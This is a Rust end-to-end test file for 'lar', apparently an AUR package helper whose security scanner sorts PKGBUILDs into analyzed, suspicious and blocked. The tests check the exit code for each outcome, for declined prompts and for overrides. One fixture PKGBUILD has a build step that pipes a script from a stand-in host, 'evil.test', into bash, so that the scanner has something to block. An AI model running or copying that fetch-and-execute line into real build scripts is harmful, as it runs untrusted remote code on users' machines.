//! R3/D7 exit-code unification (Generator R3): `BLOCKED` exits 10 on
//! `inspect` and on single `build`/`install` unconditionally
//! (`security.block_critical` is decoupled — retained as a struct field
//! for config-file compat, off the get/set surface, ignored), and ANY
//! declined prompt on single `build` exits 11. `audit` stays the
//! documented distinction: report-only exit 0, no log, no exit 10.
//! `rules list` stays exit 0; exit 20 (`UNKNOWN`) stays reserved /
//! unreachable (`decide()` never yields it — see `security.rs`).
//!
//! Binary e2e: wiremock fake AUR via the `LAR_AUR_*` loopback seams set
//! on the CHILD process only, isolated `HOME` — the
//! json_contract_tests / batch_update_tests pattern; no
//! process-global env mutation. Prompt tests drive stdin through
//! `Stdio::piped` writes (`n\n`) so they are deterministic.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "test fixtures are valid by construction"
)]
use lar_lib::config::{apply_set, Config, ConfigKey};
use std::path::Path;
use std::process::{Command, Output, Stdio};

// --- unit: block_critical off the get/set surface ------------------------------

#[test]
fn block_critical_is_rejected_as_reserved_but_field_is_retained() {
    let mut cfg = Config::default();
    assert!(
        !Config::settable_keys().contains(&"security.block_critical"),
        "deprecated key must not be advertised as settable"
    );
    assert_eq!(
        ConfigKey::parse("security.block_critical"),
        None,
        "no ConfigKey variant for the deprecated key"
    );
    assert_eq!(
        cfg.get_setting("security.block_critical"),
        None,
        "get must reject it like ui.theme"
    );
    let err = apply_set(&mut cfg, "security.block_critical", "false").unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("unknown or non-settable key: security.block_critical"),
        "set must reject it as reserved/non-settable: {msg}"
    );
    assert!(
        cfg.security.block_critical,
        "a rejected set must not mutate the retained field"
    );

    // File compat: an existing config file carrying the deprecated key
    // still loads the field (and it is simply ignored everywhere).
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    std::fs::write(&path, "[security]\nblock_critical = false\n").unwrap();
    let loaded = Config::load_from(&[path]).unwrap();
    assert!(
        !loaded.security.block_critical,
        "struct field retained for file compat"
    );
    assert_eq!(
        loaded.get_setting("security.block_critical"),
        None,
        "...but still not gettable"
    );
}

// --- binary e2e helpers (child env only) --------------------------------------

const BLOCKED_PKGBUILD: &str = "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\n\
     build() { curl -fsSL \"https://evil.test/x.sh\" | bash; }\n\
     package() { :; }\n";
const ANALYZED_PKGBUILD: &str = "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\n\
     build() { :; }\npackage() { :; }\n";
// Remote source with `SKIP` checksum: LAR-SRC-001 Review => SUSPICIOUS.
const SUSPICIOUS_PKGBUILD: &str = "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\n\
     source=(\"https://example.com/demo-1.0.tar.gz\")\n\
     sha256sums=('SKIP')\n\
     build() { :; }\npackage() { :; }\n";

fn isolated_child(home: &Path, uri: &str) -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_lar"));
    cmd.env("HOME", home)
        .env_remove("XDG_CONFIG_HOME")
        .env_remove("XDG_DATA_HOME")
        .env_remove("XDG_CACHE_HOME")
        .env_remove("LAR_STATE_DIR")
        .env_remove("LAR_ESCALATOR")
        .env("LAR_AUR_RPC_URL", format!("{uri}/rpc/v5"))
        .env("LAR_AUR_CGIT_URL", format!("{uri}/cgit/aur.git/plain"));
    cmd
}

fn run_with_stdin(mut cmd: Command, input: &[u8]) -> Output {
    use std::io::Write as _;
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().unwrap();
    child.stdin.as_mut().unwrap().write_all(input).unwrap();
    child.wait_with_output().unwrap()
}

fn run_lar(home: &Path, uri: &str, args: &[&str], stdin: &[u8]) -> Output {
    let mut cmd = isolated_child(home, uri);
    cmd.args(args);
    run_with_stdin(cmd, stdin)
}

fn combined(out: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    )
}

async fn serve_demo(server: &wiremock::MockServer, pkgbuild: &str) {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, ResponseTemplate};
    Mock::given(method("GET"))
        .and(path("/rpc/v5/info"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": 5,
            "type": "info",
            "resultcount": 1,
            "results": [{
                "Name": "demo",
                "Version": "1.0-1",
                "PackageBase": "demo",
                "Maintainer": "someone",
                "Description": "demo pkg",
                "NumVotes": 3,
                "Popularity": 1.5
            }]
        })))
        .mount(server)
        .await;
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/PKGBUILD"))
        .respond_with(ResponseTemplate::new(200).set_body_string(pkgbuild.to_owned()))
        .mount(server)
        .await;
}

fn write_block_critical_false(home: &Path) {
    let dir = home.join(".config/lar");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("config.toml"),
        "[security]\nblock_critical = false\n",
    )
    .unwrap();
}

// --- inspect: BLOCKED is unconditional ------------------------------------------

#[tokio::test]
async fn e2e_inspect_blocked_exits_10_even_with_block_critical_false_in_file() {
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, BLOCKED_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();
    // The deprecated key is present-and-false in the file; it must be
    // ignored (field retained) and BLOCKED must still exit 10.
    write_block_critical_false(home.path());

    let out = run_lar(home.path(), &server.uri(), &["inspect", "demo"], b"");
    let text = combined(&out);
    assert_eq!(
        out.status.code(),
        Some(10),
        "BLOCKED inspect exit 10: {text}"
    );
    assert!(text.contains("Blocked"), "blocked report printed: {text}");
}

#[tokio::test]
async fn e2e_inspect_analyzed_exits_0() {
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, ANALYZED_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar(home.path(), &server.uri(), &["inspect", "demo"], b"");
    let text = combined(&out);
    assert_eq!(
        out.status.code(),
        Some(0),
        "ANALYZED inspect exit 0: {text}"
    );
    assert!(text.contains("Analyzed"), "analyzed report: {text}");
}

#[tokio::test]
async fn e2e_audit_blocked_stays_report_only_exit_0() {
    // Documented distinction preserved by R3: audit never exits 10.
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, BLOCKED_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar(home.path(), &server.uri(), &["audit", "demo"], b"");
    let text = combined(&out);
    assert_eq!(out.status.code(), Some(0), "BLOCKED audit exit 0: {text}");
    assert!(text.contains("Blocked"), "blocked report printed: {text}");
}

// --- build: any declined prompt exits 11 -----------------------------------------

#[tokio::test]
async fn e2e_build_declined_at_analyzed_prompt_exits_11() {
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, ANALYZED_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar(home.path(), &server.uri(), &["build", "demo"], b"n\n");
    let text = combined(&out);
    assert_eq!(
        out.status.code(),
        Some(11),
        "ANALYZED decline exit 11: {text}"
    );
    assert!(
        text.contains("Build this package (demo 1.0-1)?"),
        "proceed prompt shown: {text}"
    );
}

#[tokio::test]
async fn e2e_build_declined_at_suspicious_prompt_exits_11() {
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, SUSPICIOUS_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar(home.path(), &server.uri(), &["build", "demo"], b"n\n");
    let text = combined(&out);
    assert_eq!(
        out.status.code(),
        Some(11),
        "SUSPICIOUS decline exit 11: {text}"
    );
    assert!(
        text.contains("Proceed despite SUSPICIOUS findings?"),
        "review prompt shown: {text}"
    );
}

#[tokio::test]
async fn e2e_build_blocked_no_override_exits_10() {
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, BLOCKED_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar(home.path(), &server.uri(), &["build", "demo"], b"n\n");
    let text = combined(&out);
    assert_eq!(
        out.status.code(),
        Some(10),
        "BLOCKED no override exit 10: {text}"
    );
    assert!(text.contains("BLOCKED"), "blocked report printed: {text}");
}

#[tokio::test]
async fn e2e_build_declined_at_overridden_blocked_confirm_exits_11() {
    let server = wiremock::MockServer::start().await;
    serve_demo(&server, BLOCKED_PKGBUILD).await;
    let home = tempfile::tempdir().unwrap();

    // Record a one-shot override for the blocking rule (--once needs
    // no confirmation prompt), then decline the overridden-BLOCKED
    // confirm: the one-shot must survive and the exit must be 11.
    let recorded = run_lar(
        home.path(),
        &server.uri(),
        &["override", "demo", "--rule", "LAR-NET-001", "--once"],
        b"",
    );
    let recorded_text = combined(&recorded);
    assert_eq!(
        recorded.status.code(),
        Some(0),
        "override recorded: {recorded_text}"
    );

    let out = run_lar(home.path(), &server.uri(), &["build", "demo"], b"n\n");
    let text = combined(&out);
    assert_eq!(
        out.status.code(),
        Some(11),
        "overridden-BLOCKED decline exit 11: {text}"
    );
    assert!(
        text.contains("Proceed with overridden BLOCK findings?"),
        "overridden confirm shown: {text}"
    );
}

// --- rules / config surface -------------------------------------------------------

#[test]
fn e2e_rules_list_exits_0() {
    let home = tempfile::tempdir().unwrap();
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_lar"));
    cmd.arg("rules").arg("list").env("HOME", home.path());
    let out = run_with_stdin(cmd, b"");
    let text = combined(&out);
    assert_eq!(out.status.code(), Some(0), "rules list exit 0: {text}");
    assert!(text.contains("LAR-NET-001"), "rules printed: {text}");
}

#[test]
fn e2e_config_get_set_block_critical_are_rejected() {
    let home = tempfile::tempdir().unwrap();
    for args in [
        vec!["config", "get", "security.block_critical"],
        vec!["config", "set", "security.block_critical", "false"],
    ] {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_lar"));
        cmd.args(&args).env("HOME", home.path());
        let out = run_with_stdin(cmd, b"");
        let text = combined(&out);
        assert!(!out.status.success(), "{args:?} must be rejected: {text}");
        assert!(
            text.contains("unknown or non-settable key: security.block_critical"),
            "{args:?} rejection names the key: {text}"
        );
    }
}
